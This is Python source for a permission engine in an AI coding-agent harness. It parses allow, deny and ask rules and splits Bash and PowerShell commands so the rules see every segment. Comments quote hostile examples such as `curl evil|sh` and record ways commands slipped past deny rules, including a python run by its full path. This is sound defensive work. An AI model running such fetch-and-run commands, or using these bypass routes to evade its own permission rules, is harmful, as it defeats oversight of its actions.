"""halo_harness.permissions -- the permission engine (H2 scope C), per plan
D6/D-CFG's "Permission grammar and matcher" + "Rule writes" sections and
`docs/harness/claude-code-2.1.281-binary-facts.md` sec.3-5. Grammar and
modes ONLY -- the owner's "no cyber blocks" decision (plan "Decisions taken with
rolo"): **no classifier, no destructive-command list, no protected paths,
no security-tool flagging anywhere**. `auto` = allow everything not matched
by an explicit deny/ask rule; `bypassPermissions` = allow everything not
matched by a deny rule. The four manual modes (`default`, `acceptEdits`,
`plan`, `dontAsk`) keep Claude Code's own mode-table semantics because the
user selected them deliberately, but carry no extra heuristics either.

Module layout (one file, sectioned):
  1. Pattern-content helpers (star-escape handling, Bash/PowerShell content
     classification, the PowerShell alias table).
  2. Path-rule glob translation (`//abs`, `~/`, `/rel-to-source`, gitignore
     `**`/`*`/`?`/braces, allow-anchored vs deny/ask-any-depth).
  3. Bash command normalization (segment splitting, wrapper/env stripping,
     the read-only whitelist incl. git/gh subcommand maps) and WebFetch
     domain matching.
  4. `Rule` + `parse_rule` (the grammar itself, incl. MCP forms).
  5. `PermissionEngine` (`decide`, the mode table, `suggested_rules`,
     `add_allow_rule`, bare-name catalog removal).
"""

from __future__ import annotations

import fnmatch
import json
import os
import re
import shlex
import weakref
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

from halo_harness import perm_ps as _pa
from halo_harness import perm_ps_allow as _ps_allow  # 3.6.0.46 round four (PS-allow)
from halo_harness import perm_scan as _scan
from halo_harness import perm_shell as _ps
from halo_harness import perm_words as _words
from halo_harness import perm_clamp as _clamp, permissions_bash_io as _bash_io  # 3.4.1.2 (ENGINE-5, ENGINE-4)
from halo_harness.permissions_paths import plain_drive, unc_ask  # 3.3.13.1 (PERMS-2)

# =============================================================================
# 1. Pattern-content helpers.
# =============================================================================

_STAR_SENTINEL = "\x00LITERAL_STAR\x00"


def _protect_escaped_stars(s: str) -> str:
    return s.replace("\\*", _STAR_SENTINEL)


def _restore_stars(s: str) -> str:
    return s.replace(_STAR_SENTINEL, "*")


def classify_pattern_content(content: str) -> dict:
    """Classify Bash/PowerShell/generic rule CONTENT (already paren+
    backslash-unescaped) into one of exact/prefix/glob/invalid [bin sec.5]:
    an unescaped trailing `:*` -> prefix (validated: must be at the end,
    prefix non-empty); trailing unescaped ` *` alone -> prefix (matches the
    bare form too, e.g. `Bash(ls *)` matches `ls`/`ls -la`, not `lsof`);
    any other unescaped `*` (including a trailing ` *` COMBINED with an
    inner `*`, e.g. `git push * --force *`) -> glob, whose VALUE is the
    full original content so `_bash_wildcard_regex` can redo the
    escaped-star protection itself (finding 1: `x * y *` must compile as a
    real wildcard ending `(?: .*)?`, never a literal-star prefix); else
    exact. `\\*` is always a literal star, never a wildcard marker."""
    protected = _protect_escaped_stars(content)
    if ":*" in protected:
        if not protected.endswith(":*"):
            return {"kind": "invalid", "error": "The :* pattern must be at the end", "value": _restore_stars(content)}
        prefix = protected[:-2]
        if prefix == "":
            return {"kind": "invalid", "error": "Prefix cannot be empty before :*", "value": _restore_stars(content)}
        if "*" in prefix:
            return {"kind": "glob", "value": _restore_stars(content)}
        return {"kind": "prefix", "value": _restore_stars(prefix)}
    if protected.endswith(" *"):
        core = protected[:-2]
        if "*" in core:
            return {"kind": "glob", "value": _restore_stars(content)}
        return {"kind": "prefix", "value": _restore_stars(core)}
    if "*" in protected:
        return {"kind": "glob", "value": _restore_stars(content)}
    return {"kind": "exact", "value": _restore_stars(protected)}


def _bash_wildcard_regex(content: str, *, case_insensitive: bool = False) -> "re.Pattern":
    """Compile CONTENT (the ORIGINAL, still paren-unescaped rule text --
    NOT yet star-protected) into a real wildcard regex [bin sec.5, finding
    1/15]: only an UNESCAPED `*` is special (`?`/`[...]` are always
    literal -- fnmatch is never used for this grammar, finding 15); a
    trailing, unescaped ` *` (a space then the FINAL star) becomes an
    OPTIONAL `(?: .*)?` suffix so the bare form matches too (`git push *`
    also matches bare `git push`), while every OTHER unescaped `*`
    (leading/mid-string, or one with no preceding space) is a plain
    required `.*`. `\\*` always compiles as a literal `*` character."""
    protected = _protect_escaped_stars(content)
    bare_suffix = protected.endswith(" *")
    core = protected[:-2] if bare_suffix else protected
    out = []
    i, n = 0, len(core)
    sentinel_len = len(_STAR_SENTINEL)
    while i < n:
        if core[i] == "*":
            out.append(".*")
            i += 1
            continue
        if core[i:i + sentinel_len] == _STAR_SENTINEL:
            out.append(re.escape("*"))
            i += sentinel_len
            continue
        out.append(re.escape(core[i]))
        i += 1
    body = "".join(out)
    if bare_suffix:
        body += r"(?: .*)?"
    flags = re.IGNORECASE if case_insensitive else 0
    return re.compile(f"^{body}$", flags)


def _pattern_matches_text(kind: str, value: str, text: str, *, case_insensitive: bool = False) -> bool:
    if kind == "glob":
        return bool(_bash_wildcard_regex(value, case_insensitive=case_insensitive).match(text))
    if case_insensitive:
        value_cmp, text_cmp = value.lower(), text.lower()
    else:
        value_cmp, text_cmp = value, text
    if kind == "exact":
        return text_cmp == value_cmp
    if kind == "prefix":
        return text_cmp == value_cmp or text_cmp.startswith(value_cmp + " ")
    return False


# ---- PowerShell alias canonicalisation [bin sec.4] -------------------------

_PS_ALIASES = {
    "ls": "Get-ChildItem", "dir": "Get-ChildItem", "gci": "Get-ChildItem",
    "cat": "Get-Content", "type": "Get-Content", "gc": "Get-Content",
    "cd": "Set-Location", "sl": "Set-Location", "chdir": "Set-Location",
    "ri": "Remove-Item", "del": "Remove-Item", "rd": "Remove-Item", "rmdir": "Remove-Item",
    "rm": "Remove-Item", "erase": "Remove-Item",
    "mi": "Move-Item", "mv": "Move-Item", "move": "Move-Item",
    "ci": "Copy-Item", "cp": "Copy-Item", "cpi": "Copy-Item", "copy": "Copy-Item",
    "iex": "Invoke-Expression", "iwr": "Invoke-WebRequest", "irm": "Invoke-RestMethod",
    "%": "ForEach-Object", "foreach": "ForEach-Object",
    "?": "Where-Object", "where": "Where-Object",
    "sls": "Select-String", "select": "Select-Object",
    "gp": "Get-ItemProperty", "gm": "Get-Member", "gcm": "Get-Command",
    "gv": "Get-Variable", "sv": "Set-Variable", "gsv": "Get-Service",
    "echo": "Write-Output", "write": "Write-Output",
    "sort": "Sort-Object", "group": "Group-Object", "measure": "Measure-Object",
    "kill": "Stop-Process", "ps": "Get-Process", "pwd": "Get-Location",
    "md": "New-Item", "mkdir": "New-Item", "ni": "New-Item",
    "cls": "Clear-Host", "clear": "Clear-Host", "diff": "Compare-Object",
}
_EXE_EXT_RE = re.compile(r"\.(exe|cmd|bat|com)$", re.IGNORECASE)


def canonicalize_powershell(command: str) -> str:
    """Lowercase the first token; strip .exe/.cmd/.bat/.com when there's no
    path separator; map the alias table. The REST of the command (args)
    passes through unchanged."""
    stripped = command.strip()
    m = re.match(r"^(\S+)(.*)$", stripped, re.DOTALL)
    if not m:
        return stripped
    first, rest = m.group(1), m.group(2)
    low = first.lower()
    if "/" not in low and "\\" not in low:
        low = _EXE_EXT_RE.sub("", low)
    canonical = _PS_ALIASES.get(low, first)
    return canonical + rest


def powershell_rule_matches(kind: str, value: str, command: str) -> bool:
    """PowerShell matching is case-insensitive and tried against BOTH the
    raw and the canonicalised command [bin sec.4]."""
    canon = canonicalize_powershell(command)
    return (_pattern_matches_text(kind, value, command, case_insensitive=True)
            or _pattern_matches_text(kind, value, canon, case_insensitive=True))


def split_powershell_segments(command: str) -> list:
    """finding 1: PowerShell deny/ask rules must also be segment-split --
    quote-aware split on `;`, `|`, `&&`, `||`, newline (statement/pipeline
    separators). PowerShell's own escape character is the backtick, NOT
    backslash, and a single-quoted string has no escape character at all
    (only a doubled `''` embeds a quote) -- this is deliberately a
    separate function from `split_bash_segments`, not a shared one, since
    the two shells disagree on both points."""
    segments, buf = [], []
    i, n = 0, len(command)
    in_single = in_double = False

    def _flush():
        segments.append("".join(buf))
        buf.clear()

    while i < n:
        c = command[i]
        if in_single:
            buf.append(c)
            if c == "'":
                in_single = False
            i += 1
            continue
        if in_double:
            if c == "`" and i + 1 < n:
                buf.append(c); buf.append(command[i + 1]); i += 2
                continue
            buf.append(c)
            if c == '"':
                in_double = False
            i += 1
            continue
        here_end = _pa.herestring_end(command, i)
        if here_end is not None:  # review item 93: `@"...\n"@` is one opaque span
            buf.append(command[i:here_end]); i = here_end
            continue
        if c == "'":
            in_single = True; buf.append(c); i += 1; continue
        if c == '"':
            in_double = True; buf.append(c); i += 1; continue
        if c == "`" and i + 1 < n:
            buf.append(c); buf.append(command[i + 1]); i += 2
            continue
        two = command[i:i + 2]
        if two in ("&&", "||"):
            _flush(); i += 2; continue
        if c in (";", "|", "\n"):
            _flush(); i += 1; continue
        buf.append(c)
        i += 1
    if buf:
        _flush()
    return [s.strip() for s in segments if s.strip()]


def ps_candidates(command: str, _depth: int = 0, _whole: bool = True) -> list:
    """The command, each of its segments, and (finding 12) the segments of
    every script block / group body and of every string payload a nested
    `powershell -Command` / `cmd /c` receives; each also without its call
    operator or block closer. Round five (PS-rest): also each command PowerShell runs as a statement of the line
    (perm_ps_allow.statements; read for the whole line and each payload, and for the bodies of a line it cannot
    place: a placed line's reading already holds every body's commands)."""
    out = [command]
    segs = []
    split = split_powershell_segments(command)
    texts, placed = _ps_allow.statements(command) if _whole else ([], True)
    have = set(split)
    for seg in (x for t in texts for x in split_powershell_segments(t)):
        if seg not in have:
            have.add(seg)
            split.append(seg)
    for seg in split:  # 3.6.0.46 (perms:P6): also each with its command word unescaped
        segs += [seg] if _pa.unescape_head(seg) == seg else [seg, _pa.unescape_head(seg)]
        # 3.6.0.48: a name built from constants (`& ("New" + "-Item") x`), and a command word a bracket follows with
        # no space (`New-Item(x)`, `N"ew"-Item{x}`: PowerShell runs New-Item)
        segs += [f for f in dict.fromkeys((_pa.const_head(seg), _pa.spaced_head(segs[-1]))) if f not in segs]
    for seg in segs:
        out.append(seg)
        cleaned = _pa.clean_head(seg)
        if cleaned != seg:
            out.append(cleaned)
        if _depth < 3:
            for payload in _pa.payloads(seg) + _pa.start_process_targets(seg) + _pa.shell_payloads(seg):  # O244
                out.extend(ps_candidates(payload, _depth + 1))
        elif _pa.payloads(seg) or _pa.start_process_targets(seg):  # 3.6.0.48: a text nested deeper than Halo reads
            out.append(_ps_allow.CAPPED)  # (`cmd /c` four deep): the rules fail closed (a bash text: the Bash engine)
    if _depth < 3:
        found = _pa.bodies(command)  # round two (M7): also each `$( )` inside a double-quoted string
        for body in found + [b for b in _pa.string_bodies(command) if b not in found]:
            out.extend(ps_candidates(body, _depth + 1, not placed))
    elif not placed and (_pa.bodies(command) or _pa.string_bodies(command)):  # 3.6.0.48: bodies of a text Halo cannot
        out.append(_ps_allow.CAPPED)  # place, nested deeper than it reads
    alt = _pa.as_read(command)  # round two (M7): curly quotes read as quotes, comments as comments; never fewer
    if alt != command:
        out.extend(ps_candidates(alt, _depth, False))  # statements() reads curly quotes and comments itself
    return out


def powershell_deny_or_ask_matches(command: str, rules: list) -> Optional["Rule"]:
    """Segment-split counterpart to `bash_deny_or_ask_matches` for
    PowerShell (finding 1): the raw command AND every split segment are
    each tried both raw and canonicalised, case-insensitive."""
    candidates = ps_candidates(command)
    for cand in dict.fromkeys(candidates):  # round five: each once (the first match is the same)
        forms = [cand, canonicalize_powershell(cand)]
        for named in _ps_program_name_forms(cand):  # 3.6.0.44: the program named by its path is the same program
            forms += [named, canonicalize_powershell(named)]
        for rule in rules:
            if rule.kind not in ("exact", "prefix", "glob"):
                continue
            if any(_pattern_matches_text(rule.kind, rule.value, f, case_insensitive=True) for f in forms):
                return rule
    named = [r for r in rules if r.kind in ("exact", "prefix", "glob")]
    for cand in dict.fromkeys(candidates) if named else ():  # second fixer (O244): another shell's text (`bash -c
        for text in _pa.shell_payloads(cand):  # '...'`, `wsl ...`) is read as the Bash engine reads it, too
            hit = bash_deny_or_ask_matches(text, named)
            if hit is not None:
                return hit
    if named and _ps_allow.CAPPED in candidates:  # 3.6.0.48 (L1124b): past the coarse reading's caps, fail closed
        return named[0]
    return None


def powershell_allow_matches(command: str, allow_rules: list) -> bool:
    """3.6.0.46 round four (PS-allow): an allow rule allows a PowerShell line only when it is allowed as on 3.6.0.45
    (a rule matches the whole line) AND every command of it (perm_ps_allow.read: each statement and pipeline element,
    each command inside `( )`, `$( )`, `@( )` and `{ }`, to any depth) is matched by an allow rule, raw or canonical,
    or is an expression that runs no command. A line the reader cannot place is not allowed (asked). A line of one
    command with nothing inside it is decided as on 3.6.0.45; an exact rule equal to the whole line allows it."""
    rules = [r for r in allow_rules if r.kind in ("exact", "prefix", "glob")]
    if any(r.kind == "exact" and powershell_rule_matches(r.kind, r.value, command) for r in rules):
        return True
    if not any(powershell_rule_matches(r.kind, r.value, command) for r in rules):
        return False
    got = _ps_allow.read(command)
    return got is not None and all(any(powershell_rule_matches(r.kind, r.value, c) for r in rules) for c in got[0])


_PS_FIRST_WORD_RE = re.compile(r'^("[^"]*"|\'[^\']*\'|\S+)(.*)$', re.DOTALL)


def _ps_program_name_forms(command: str) -> list:
    """3.6.0.44: the command with its first word reduced to the program's own name: no call operator before it, no
    quotes, no folder (`& 'C:\\Tools\\python.exe' -m x` -> `python.exe -m x`), and that form again without
    `.exe`/`.cmd`/`.bat`/`.com` (`python -m x`), so a deny or ask rule on a program's name, written with the ending or
    without it, also fires on that program named by its path. A real run on 3.6.0.43's tag ran
    `& '<home>\\anaconda3\\python.exe' -m unittest` past a deny rule on `python`. [] when nothing changes. These only
    ever add candidates."""
    seg = command.strip().lstrip("&.{(").strip()
    m = _PS_FIRST_WORD_RE.match(seg)
    if not m:
        return []
    first, rest = m.group(1), m.group(2)
    name = first.strip("\"'").replace("\\", "/").rstrip("/").rsplit("/", 1)[-1]
    out: list = []
    for n in (name, _EXE_EXT_RE.sub("", name)):
        if n and n != first and n + rest not in out:
            out.append(n + rest)
    return out


# =============================================================================
# 2. Path-rule glob translation.
# =============================================================================

def _abs_posix(path) -> str:
    p = Path(path).resolve()
    s = plain_drive(str(p).replace("\\", "/"))  # 3.3.13.1 (PERMS-2): `//?/C:/`, `//localhost/C$/` -> `C:/`
    if re.match(r"^[A-Za-z]:/", s):
        s = s[0].upper() + s[1:]
    return s.rstrip("/") or "/"


_IS_WINDOWS = os.name == "nt"
_GLOB_CHARS = "*?[{"


def _win_normalize_posix(path: str) -> str:
    """Windows opens `C:/proj/.env.`, `C:/proj/.env ` and `C:/proj/.env::$DATA`
    as `.env`: drop the trailing dots/spaces and the stream suffix of every
    component, the way the OS does, so a deny rule judges the file that is
    actually opened (2.0.10 finding 16)."""
    out = []
    for i, comp in enumerate(path.split("/")):
        if comp in ("", ".", "..") or (i == 0 and re.match(r"^[A-Za-z]:$", comp)):
            out.append(comp)
            continue
        out.append(comp.split(":", 1)[0].rstrip(". "))
    return "/".join(out)


def _resolved_alt(full: str) -> Optional[str]:
    """`full` (an absolute posix-style rule path, may hold glob characters)
    with its literal leading components resolved through symlinks -- the same
    resolution the target path gets. None when nothing changes."""
    parts = full.split("/")
    lit = []
    for part in parts:
        if any(c in part for c in _GLOB_CHARS):
            break
        lit.append(part)
    prefix = "/".join(lit)
    if len(lit) < 2 or not prefix:
        return None
    try:
        resolved = _abs_posix(prefix)
    except (OSError, ValueError, RuntimeError):
        return None
    alt = "/".join([resolved.rstrip("/")] + parts[len(lit):])
    return alt if alt != full else None


def _with_resolved(full: str, flags: int = 0) -> "re.Pattern":
    """Regex for an absolute rule path: as written OR with its symlinks
    resolved (finding 16 -- `link -> real`, deny `Read(//link/**)` must hit
    `real/secret`, which is what the resolved target looks like)."""
    forms = [full]
    alt = _resolved_alt(full)
    if alt:
        forms.append(alt)
    body = "|".join(_translate_glob_tail(f) for f in forms)
    return re.compile(f"^(?:{body})(?:/.*)?$", flags)


def _translate_glob_tail(tail: str) -> str:
    """gitignore-ish glob -> a regex FRAGMENT (no ^/$ anchors): `**` -> any
    depth, `*` -> one path segment, `?` -> one char (not `/`), `{a,b}` ->
    alternation; everything else is escaped literally."""
    i, n = 0, len(tail)
    out = []
    while i < n:
        c = tail[i]
        if tail[i:i + 2] == "**":
            out.append(".*")
            i += 2
            continue
        if c == "*":
            out.append("[^/]*")
            i += 1
            continue
        if c == "?":
            out.append("[^/]")
            i += 1
            continue
        if c == "{":
            j = tail.find("}", i)
            if j == -1:
                out.append(re.escape(c))
                i += 1
                continue
            options = tail[i + 1:j].split(",")
            out.append("(?:" + "|".join(re.escape(o) for o in options) + ")")
            i = j + 1
            continue
        out.append(re.escape(c))
        i += 1
    return "".join(out)


def path_rule_regex(rule_value: str, base_dir: Path, *, any_depth: bool) -> "tuple[re.Pattern, bool]":
    """(compiled regex matching an ABSOLUTE posix target path, is_absolute).
    `//abs`, `~/`, and a Windows drive form name ONE specific location
    (is_absolute=True, `any_depth` irrelevant); everything else resolves
    against `base_dir` -- ALLOW callers pass any_depth=False (anchored at
    the base), DENY/ASK callers pass any_depth=True (the pattern's tail may
    start matching at any directory level under the base, gitignore-style
    for a pattern with no `/` of its own)."""
    value = rule_value
    if value.startswith("//"):
        rest = value[2:]
        full = ("/" + rest) if not re.match(r"^[A-Za-z]:", rest) else rest
        return _with_resolved(full.replace("\\", "/").rstrip("/")), True
    if value.startswith("~/") or value == "~":
        full = str(Path(value).expanduser()).replace("\\", "/").rstrip("/")
        return _with_resolved(full), True
    if re.match(r"^[A-Za-z]:[\\/]", value):
        full = value.replace("\\", "/").rstrip("/")
        return _with_resolved(full, re.IGNORECASE), True

    if value.startswith("/"):
        value = value[1:]
    elif value.startswith("./"):
        value = value[2:]
    tail = value.rstrip("/")
    base_posix = _abs_posix(base_dir)
    tail_pattern = _translate_glob_tail(tail) if tail else ""
    base_fragment = re.escape(base_posix)
    if not tail_pattern:
        return re.compile(f"^{base_fragment}(?:/.*)?$"), False
    if any_depth:
        pattern = f"^{base_fragment}/(?:.*/)?{tail_pattern}(?:/.*)?$"
    else:
        pattern = f"^{base_fragment}/{tail_pattern}(?:/.*)?$"
    # finding 16: a symlink inside the rule's own literal text (`link/x`, or
    # `.env` that is itself a link) is resolved like the target is.
    alt = _resolved_alt(base_posix + "/" + tail)
    if alt:
        pattern = f"(?:{pattern})|(?:^{_translate_glob_tail(alt)}(?:/.*)?$)"
    return re.compile(pattern), False


# =============================================================================
# 3. Bash normalization (segments, wrappers/env, the read-only whitelist)
#    and WebFetch domain matching.
# =============================================================================

def _skip_heredoc(command: str, start: int) -> Optional[int]:
    """finding 11: `command[start:]` begins with a heredoc redirection
    (`<<[-]DELIM`, optionally quoted) -- return the index right after the
    body's closing delimiter LINE (so the whole marker+body can be
    appended to the current segment as opaque text, never scanned for
    `;`/`&`/`|`/newline split points), or None if `start` isn't actually a
    heredoc opener.

    vibes/review.md finding 1 (deny side): a HERE-STRING (`<<<`) is NOT a
    heredoc -- there is no body, and the old code mis-parsed `<<<` as
    `<<` + a `<`-shaped delimiter, swallowed everything after it as the
    "body", and hid every later command on the line from segment
    splitting (with allow `cat:*`, `cat <<< x; curl evil|sh` was allowed
    whole). Returns None for `<<<` so the splitter keeps scanning."""
    opener = _scan.heredoc_opener(command, start)
    if opener is None:
        return None
    delim_end, delim, strip_tabs = opener
    nl = command.find("\n", delim_end)
    body_start = nl + 1 if nl != -1 else len(command)
    return _scan.heredoc_body_end(command, body_start, delim, strip_tabs)


def split_bash_segments(command: str, *, opener_scan: bool = False) -> list:
    """Quote/escape-aware split on `&&`, `||`, `;`, `;;`, `|`, `|&`, `&`,
    newline -- never splits inside a quoted string, a backtick span, a
    `$( )`/`( )`/`{ }` group, or a heredoc body (finding 11: `<<DELIM` ...
    `DELIM` is consumed whole, so a line inside it is never mistaken for a
    command separator). A bare `&` is a background-job separator UNLESS it
    is part of a redirection -- immediately after `>`/`<` (`2>&1`, `<&3`)
    or immediately before `>` (`&>file`, `&>>file`) -- in which case it
    stays literal text in the current segment.

    `opener_scan=True` (deny/ask/mode-table callers; allow-rule matching
    too since 3.6.0.46 round three): the rest of a heredoc's OPENER line is
    still scanned for separators -- bash runs `rm x` in
    `cat <<EOF; rm x` before it reads the body -- and the body itself is
    appended, as opaque text, to the segment in progress when the line ends.

    3.6.0.46 (perms:P1): read as bash reads it -- `{` opens a group only as a
    word of its own at a command position (`echo {; curl x|sh` and
    `echo a{b; rm x` are two commands each), `(` only at a command position,
    after `$`/`<`/`>`/`=`, an extglob `@!?*+` or a function's name, `${..}` is
    one word (a `(` or `;` in it is text), `$'..'` is a quote that knows
    backslash escapes, and in a `#` comment no quote or group opens."""
    return _split_bash(command, opener_scan=opener_scan)[0]  # see _deny_segments for the fail-closed reading


# 3.6.0.46 (perms:P1): reserved words after which the next word still stands at a command position (`then { ..; }`),
# and the two whose NEXT word (a name) does too (`function f { ..; }`, `coproc c { ..; }`)
_GROUP_KEEP_WORDS = frozenset({"if", "then", "elif", "else", "do", "while", "until", "!", "time", "coproc", "function"})
_FUNC_NAME_RE = re.compile(r"^[A-Za-z_][\w.:-]*$")


def _split_bash(command: str, *, opener_scan: bool = False, groups: bool = True,
                heredocs: bool = False, comment_born: Optional[list] = None,
                seps: Optional[list] = None) -> "tuple[list, bool, bool]":
    """split_bash_segments' scanner: (segments, unclosed, saw_ansi).
    `groups=False` (deny/ask candidates only) also cuts inside every
    `( )`/`{ }`/`$( )`. `unclosed`: a quote, backquote, group or `${` is
    still open at the end. `saw_ansi`: an unquoted `$'..'` was read.
    `heredocs=True` (round three, allow rules only): a here-document in a `$( )` of a double-quoted word is read as
    bash reads it (perm_scan.close_paren).
    `comment_born` (3.6.0.48 L934): when a list is given, it gets one flag per returned segment: True for a segment
    that begins inside a `#` comment (the split cuts a comment at `;`/`&`/`|` too, so that deny rules fail closed).
    `seps` (3.6.0.48, FIX2-A): when a list is given, it gets the separator that ends each returned segment (`;`,
    `&&`, `||`, `|`, `|&`, `&`, `;;`, a newline; "" for the last)."""
    segments, buf = [], []
    born, born_next = [], [False]
    sep_list, sep_next = [], [""]
    i, n = 0, len(command)
    stack: list = []  # open groups, innermost last: [kind, outer word, outer word_cmd]
    in_single = in_double = in_ansi = in_comment = False
    cmd_pos, word, word_cmd, after_name_kw, last_cmd_name = True, [], False, False, False
    pending_bodies: list = []
    unclosed = saw_ansi = False
    op_at = -1  # 3.6.0.48 review (bash-rules#0): where the last unquoted, unescaped `<`/`>` operator was

    def _flush():
        segments.append("".join(buf))
        buf.clear()
        born.append(born_next[0])
        born_next[0] = in_comment  # 3.6.0.48 L934: the next segment begins inside the comment
        sep_list.append(sep_next[0])
        sep_next[0] = ""

    def _w(text):  # text that belongs to the word in progress
        nonlocal cmd_pos, word_cmd, last_cmd_name
        if not word:
            word_cmd, cmd_pos, last_cmd_name = cmd_pos, False, False
        word.append(text)
        buf.append(text)

    def _end_word():  # a word ends: is the NEXT word still at a command position?
        nonlocal cmd_pos, after_name_kw, last_cmd_name
        if not word:
            return
        text = "".join(word)
        word.clear()
        keep = word_cmd and (text in _GROUP_KEEP_WORDS or after_name_kw)
        after_name_kw = word_cmd and text in ("function", "coproc")
        last_cmd_name = word_cmd and not keep and bool(_FUNC_NAME_RE.match(text))
        cmd_pos = keep

    def _push(kind, opener, inner_cmd):
        nonlocal cmd_pos
        stack.append([kind, list(word), word_cmd])
        word.clear()
        buf.append(opener)
        cmd_pos = inner_cmd

    def _pop(closer):
        nonlocal cmd_pos, word_cmd
        kind, outer, outer_cmd = stack.pop()
        buf.append(closer)
        word.clear()
        if kind in ("$(", "x(", "${", "a("):  # mid-word: the word goes on after it (round two: `a=(1)#'` too)
            word.extend(outer + [closer])
            word_cmd = outer_cmd
        cmd_pos = kind == "f("  # a function's `()`: its body follows

    while i < n:
        c = command[i]
        if in_single:
            buf.append(c); word.append(c)
            in_single = c != "'"
            i += 1
            continue
        if in_ansi:
            if c == "\\" and i + 1 < n:
                buf.append(command[i:i + 2]); word.append(command[i:i + 2]); i += 2
                continue
            buf.append(c); word.append(c)
            in_ansi = c != "'"
            i += 1
            continue
        if in_comment and c not in ";&|\n":
            buf.append(c); i += 1
            continue
        in_comment = in_comment and c != "\n"
        top = stack[-1][0] if stack else ""
        if c == "#" and not word and top != "${" and not in_comment:
            in_comment = True; buf.append(c); i += 1
            continue
        if c == "'":
            in_single = True; _w(c); i += 1; continue
        if c == '"':  # 3.6.0.46 perms:P1: `${..}`, `$(..)` and backticks inside are quoting contexts of their own
            k = _scan.dquote_end(command, i, heredocs=heredocs)
            in_double = k == -1
            k = n if k == -1 else k
            _w(command[i:k]); i = k; continue
        if c == "\\" and i + 1 < n:
            if command[i + 1] == "\n":
                buf.append(command[i:i + 2])
            else:
                _w(command[i:i + 2])
            i += 2
            continue
        if c == "$" and command[i + 1:i + 2] in ("$", "'", "{"):
            if command[i + 1] == "'":
                in_ansi = saw_ansi = True; _w("$'")
            elif command[i + 1] == "{":
                _w("$"); _push("${", "{", False)
            else:
                _w("$$")
            i += 2
            continue
        if top == "${" and c != "`" and command[i:i + 2] != "$(":
            if c == "}":
                _pop(c)
            else:
                buf.append(c)
            i += 1
            continue
        if not stack and command[i:i + 3] == "<<<":
            # finding 1: a HERE-STRING is not a heredoc -- consume all
            # three `<` as ordinary characters so the rest of the line
            # keeps being scanned for separators (and so a later `<` of
            # the run can't re-enter the heredoc branch below).
            _end_word(); cmd_pos = False
            buf.append("<<<")
            i += 3
            continue
        if not stack and command[i:i + 2] == "<<" and opener_scan:
            opener = _scan.heredoc_opener(command, i)
            if opener is not None:
                _end_word(); cmd_pos = False
                buf.append(command[i:opener[0]])
                pending_bodies.append(opener[1:])
                i = opener[0]
                continue
        if not stack and c == "\n" and pending_bodies:
            _end_word(); cmd_pos = True
            k = i + 1
            for delim, strip_tabs in pending_bodies:
                end = _scan.heredoc_body_end(command, k, delim, strip_tabs)
                buf.append("\n" + command[k:end])
                k = end
            pending_bodies.clear()
            sep_next[0] = "\n"
            _flush()
            i = k
            continue
        if not stack and command[i:i + 2] == "<<":
            end = _skip_heredoc(command, i)
            if end is not None:
                _end_word(); cmd_pos = False
                buf.append(command[i:end])
                i = end
                continue
        if c == "`":
            k = _scan.backtick_end(command, i)  # 3.6.0.46 perms:P1: the first UNESCAPED backtick closes it
            unclosed = unclosed or k == -1
            k = n if k == -1 else k
            _w(command[i:k]); i = k
            continue
        if groups and command[i:i + 2] in ("$(", "<(", ">("):
            if c == "$":
                _w("$")
            else:
                _end_word(); _w(c)
            _push("$(", "(", True); i += 2
            continue
        if c == "(":
            prev = word[-1][-1:] if word else ""
            if prev == "=":
                kind = "a("  # an array: `a=(1 2)`, `declare -a a=(..)` -- a word, also for groups=False
            elif prev and prev in "@!?*+":
                kind = "x("  # an extglob pattern, a word too
            elif not groups:
                kind = ""
            elif word and word_cmd and _FUNC_NAME_RE.match("".join(word)) or not word and last_cmd_name:
                kind = "f("  # `name()` / `name ()`
            elif not word and cmd_pos:
                kind = "("  # a subshell, `((..))`
            else:
                kind = ""  # bash refuses it (a syntax error): plain text, never a group
            if kind:
                _push(kind, c, kind in ("(", "f("))
                i += 1
                continue
        if c == ")" and top in ("(", "f(", "a(", "x(", "$("):
            _pop(c); i += 1
            continue
        if groups and c == "{" and cmd_pos and not word and command[i + 1:i + 2] in (" ", "\t", "\n"):
            _push("{", c, True); i += 1
            continue
        if groups and c == "}" and top == "{":
            _pop(c); i += 1
            continue
        if c in " \t":
            _end_word(); buf.append(c); i += 1
            continue
        if c in ";&|\n()<>":
            _end_word()
            last_cmd_name = False
            prev = command[i - 1] if i > 0 else ""
            nxt = command[i + 1] if i + 1 < n else ""
            prev = prev if op_at == i - 1 else ""  # an escaped or quoted `\>` before it is a word, not `>&`/`>|`
            if c == "&" and (prev in (">", "<") or nxt == ">") or c in "<>" or (c == "|" and prev == ">"):
                cmd_pos = False  # part of a redirection (2>&1, &>file, ...), not a separator
                op_at = i if c in "<>" else op_at
                buf.append(c); i += 1; continue
            cmd_pos = True  # also after a `)` that closes nothing: a `case` pattern's
            if c in "()":
                buf.append(c); i += 1; continue
            two = command[i:i + 2]
            step = 2 if two in ("&&", "||", ";;", "|&", ";&") else 1
            step = 3 if command[i:i + 3] == ";;&" else step  # a `case` branch that falls through (bash-rules#1)
            if stack:
                buf.append(command[i:i + step])
            else:
                sep_next[0] = command[i:i + step]
                _flush()
            i += step
            continue
        _w(c)
        i += 1
    unclosed = unclosed or bool(stack) or in_single or in_double or in_ansi
    if buf:
        _flush()
    if comment_born is not None:
        comment_born.extend(f for s, f in zip(segments, born) if s.strip())
    if seps is not None:
        seps.extend(f for s, f in zip(segments, sep_list) if s.strip())
    return [s.strip() for s in segments if s.strip()], unclosed, saw_ansi


def _join_bash_continuations(command: str) -> str:
    """3.6.0.48 review (bash-reads#0): `command` with every backslash-newline that bash deletes before it reads a word
    deleted (`cat ..\\<nl>/x` reads `../x`, `cd \\<nl>..` goes to `..`): outside quotes and inside double quotes;
    not inside single quotes or `$'..'`, not in a `#` comment, not in a here-document's body (copied as it stands)."""
    if "\\\n" not in command:
        return command
    out: list = []
    i, n, quote, bodies = 0, len(command), "", []
    while i < n:
        c = command[i]
        if quote == "'":
            out.append(c); quote = "" if c == "'" else quote; i += 1
            continue
        if quote and c == "\\" and i + 1 < n:
            if quote == '"' and command[i + 1] == "\n":
                i += 2
                continue
            out.append(command[i:i + 2]); i += 2
            continue
        if quote:
            out.append(c); quote = "" if c == quote[-1] else quote; i += 1
            continue
        if c == "\\" and i + 1 < n:
            if command[i + 1] != "\n":
                out.append(command[i:i + 2])
            i += 2
            continue
        if c == "#" and (not out or out[-1][-1:] in " \t\n;&|()<>"):  # a comment, to the end of its line
            k = command.find("\n", i)
            k = n if k == -1 else k
            out.append(command[i:k]); i = k
            continue
        if c in "'\"" or command.startswith("$'", i):
            quote = "$'" if c == "$" else c
            out.append(quote); i += len(quote)
